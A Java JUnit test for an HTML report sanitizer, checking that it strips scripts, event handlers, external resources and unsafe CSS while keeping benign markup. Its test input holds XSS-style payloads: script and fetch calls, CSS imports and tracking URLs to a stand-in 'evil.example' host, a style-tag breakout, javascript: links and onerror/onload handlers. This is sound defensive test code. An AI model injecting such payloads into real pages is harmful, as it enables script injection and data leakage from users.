package com.desktopautomation.orchestrator.capabilities.compare;

import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import org.junit.jupiter.api.Test;

class HtmlReportSanitizerTest {

    private final HtmlReportSanitizer sanitizer = new HtmlReportSanitizer();

    @Test
    void stripsScriptsEventHandlersExternalResourcesAndUnsafeCss() {
        String malicious =
                """
                <style>
                  @import url('https://evil.example/steal.css');
                  .card { background: url(https://evil.example/track.png); width: expression(alert(1)); color: #f8fafc; }
                  .x { -moz-binding: url(http://evil); }
                  /* </style><script>alert('breakout')</script> */
                </style>
                <main class="report">
                  <script>fetch('https://evil.example')</script>
                  <iframe src="https://evil.example"></iframe>
                  <svg onload="alert(1)"><script>alert(2)</script></svg>
                  <img src="https://evil.example/pixel.png" onerror="alert(3)" />
                  <form action="https://evil.example"><input type="text"/><button>Submit</button></form>
                  <div onclick="steal()" style="background-image: url('https://evil.example/a.jpg'); color: #10b981;">
                    <a href="javascript:alert(4)">Click</a>
                    <h1>Verified Winner</h1>
                    <p>Battery lasts <strong>18 hours</strong> with zero thermal throttling.</p>
                  </div>
                </main>
                """;

        HtmlReportSanitizer.SanitizedHtmlResult result = sanitizer.sanitize(malicious);

        assertFalse(result.emptyOrBroken());
        assertTrue(result.strippedCount() > 0);
        String out = result.sanitizedHtml();
        String lower = out.toLowerCase();

        assertFalse(lower.contains("<script"));
        assertFalse(lower.contains("<iframe"));
        assertFalse(lower.contains("<svg"));
        assertFalse(lower.contains("<img"));
        assertFalse(lower.contains("<form"));
        assertFalse(lower.contains("<input"));
        assertFalse(lower.contains("<button"));
        assertFalse(lower.contains("onclick"));
        assertFalse(lower.contains("onerror"));
        assertFalse(lower.contains("onload"));
        assertFalse(lower.contains("javascript:"));
        assertFalse(lower.contains("evil.example"));
        assertFalse(lower.contains("expression("));
        assertFalse(lower.contains("-moz-binding"));

        // Preserves safe semantic content and benign CSS colors
        assertTrue(out.contains("<h1>Verified Winner</h1>"));
        assertTrue(out.contains("<strong>18 hours</strong>"));
        assertTrue(out.contains("#10b981"));
        assertTrue(out.contains("#f8fafc"));
    }

    @Test
    void detectsEmptyOrBrokenHtmlForFallbackRendering() {
        HtmlReportSanitizer.SanitizedHtmlResult emptyRes = sanitizer.sanitize("   ");
        assertTrue(emptyRes.emptyOrBroken());

        HtmlReportSanitizer.SanitizedHtmlResult strippedOnlyRes =
                sanitizer.sanitize("<script>alert(1)</script><img src='x'/>");
        assertTrue(strippedOnlyRes.emptyOrBroken());
    }
}
